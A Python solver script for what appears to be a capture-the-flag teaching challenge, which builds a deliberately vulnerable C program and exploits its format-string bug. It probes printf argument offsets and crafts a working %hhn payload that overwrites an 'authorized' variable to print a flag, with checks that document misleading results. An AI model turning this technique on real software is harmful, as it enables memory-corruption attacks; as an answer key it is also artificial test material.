#!/usr/bin/env python3
"""Make a printf write into a variable it was only supposed to read.

    python3 solvers/pwn02.py

Needs gcc and nothing else. No debugger, no pwntools. The target contains one
bug: it hands your input straight to printf as a format string. Everything
below is what that one line allows.

The last line is the one verify.py checks: "7 passed, 0 failed".
"""

import os
import struct
import subprocess
import sys

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from pwn01 import sym_addr  # the same forty-line ELF symbol walk, reused

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
SRC = os.path.join(ROOT, "pwn02", "vuln.c")
BIN = os.path.join(ROOT, "pwn02", "vuln")
FLAG_TEXT = "pwn{the_print_was_given_your_words}"

RESULTS = []


def check(label, ok, detail=""):
    RESULTS.append(bool(ok))
    print(("  ok   " if ok else "  FAIL ") + label + (": " + detail if detail else ""))


def build():
    if os.path.exists(BIN) and os.path.getmtime(BIN) > os.path.getmtime(SRC):
        return
    subprocess.run(
        ["gcc", "-Wall", "-Wformat-security", "-fno-stack-protector",
         "-no-pie", "-O0", "-o", BIN, SRC],
        check=True,
        cwd=os.path.dirname(SRC),
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )


def run(payload):
    p = subprocess.run([BIN], input=payload, capture_output=True,
                       cwd=os.path.dirname(SRC))
    return p.returncode, p.stdout.decode("latin1")


def find_index():
    """Which printf argument is the first eight bytes of the input buffer?

    Not a constant. It is decided by the compiler's frame layout, so the one
    honest way to get it is to send eight known bytes and ask printf where
    they landed. Offsets 1..40 cover every frame this file has been built in.
    """
    marker = b"AAAAAAAA"
    probe = marker + b"".join(b".%%%d$p" % i for i in range(1, 41)) + b"\n"
    _rc, out = run(probe)
    want = "0x" + "%016x" % int.from_bytes(marker, "little")
    for i, piece in enumerate(out.split(".")[1:], start=1):
        if piece.strip() == want:
            return i
    return None


def exploit(base):
    """Print exactly one character, then write the count 1 into `authorized`.

    Layout matters and is the whole exercise: the format string sits first,
    padded to 16 bytes so that the address below lands on an 8-byte boundary.
    Then the address, as raw bytes, which printf only ever sees as data.
    """
    fmt = ("%%%d$c%%%d$hhn" % (base + 1, base + 2)).encode()
    fmt = fmt.ljust(16, b".")
    return fmt + struct.pack("<Q", sym_addr(BIN, "authorized")) + b"\n"


def main():
    build()
    auth = sym_addr(BIN, "authorized")
    print("  built pwn02/vuln from pwn02/vuln.c, guard rails off, no PIE, no optimiser")
    print("  the variable to change sits at 0x%x, read from the ELF symbol table" % auth)
    print("  (that number is yours, not the case file's: it depends on the compiler,")
    print("   which is why the payload is built from it instead of typed in.)")

    rc, out = run(b"hello\n")
    check("the program never prints the flag without authorization",
          FLAG_TEXT not in out and "not authorized" in out)

    # --- three results that look like something and are not ---
    rc, out = run(b"hello\n")
    print("  false result 1: plain name, exit %d, flag printed: %s"
          % (rc, FLAG_TEXT in out))
    check("a clean exit proves nothing: no crash, no flag",
          rc == 0 and FLAG_TEXT not in out)

    rc, out = run(b"%p.%p.%p\n")
    leaked = len([t for t in out.split(".")
                  if t.startswith("0x") or t.strip() == "(nil)"])
    print("  false result 2: pointer probes, %d of 3 printed as values, flag printed: %s"
          % (leaked, FLAG_TEXT in out))
    check("leaked addresses look like progress and are not the flag",
          leaked >= 1 and rc == 0 and FLAG_TEXT not in out)

    rc, out = run(b"%s\n")
    sig = abs(rc) if rc < 0 else 0
    print("  false result 3: a bare %%s, killed by signal %d, flag printed: %s"
          % (sig, FLAG_TEXT in out))
    check("a crash is not a win either", rc != 0 and FLAG_TEXT not in out)

    # --- the move ---
    base = find_index()
    print("  probe: the input buffer starts at argument %s on this build"
          % (base if base is not None else "not found in 1..40"))
    check("the argument position is found, not assumed", base is not None)
    if base is None:
        print("  stopping: without the argument position there is no payload to build")
        print("%d passed, %d failed" % (sum(RESULTS), len(RESULTS) - sum(RESULTS)))
        return 1

    payload = exploit(base)
    print("  payload: %d bytes = %d bytes of format string and padding + 8 bytes"
          % (len(payload) - 1, len(payload) - 9) + " of address")
    rc, out = run(payload)
    print("  flag printed: %s, exit %d" % (FLAG_TEXT in out, rc))
    check("wrote 1 into authorised and the flag came out", FLAG_TEXT in out)

    # --- the habit: a payload that is one slot out of place ---
    off = ("%%%d$c%%%d$hhn" % (base + 1, base + 2)).encode().ljust(8, b".")
    off = off + b"........" + struct.pack("<Q", auth) + b"\n"
    rc, out = run(off)
    sig = abs(rc) if rc < 0 else 0
    print("  one slot off: killed by signal %d, flag printed: %s"
          % (sig, FLAG_TEXT in out))
    check("an address one slot off crashes instead of writing the right byte",
          FLAG_TEXT not in out)

    passed = sum(RESULTS)
    print("%d passed, %d failed" % (passed, len(RESULTS) - passed))
    return 0 if passed == len(RESULTS) else 1


if __name__ == "__main__":
    sys.exit(main())
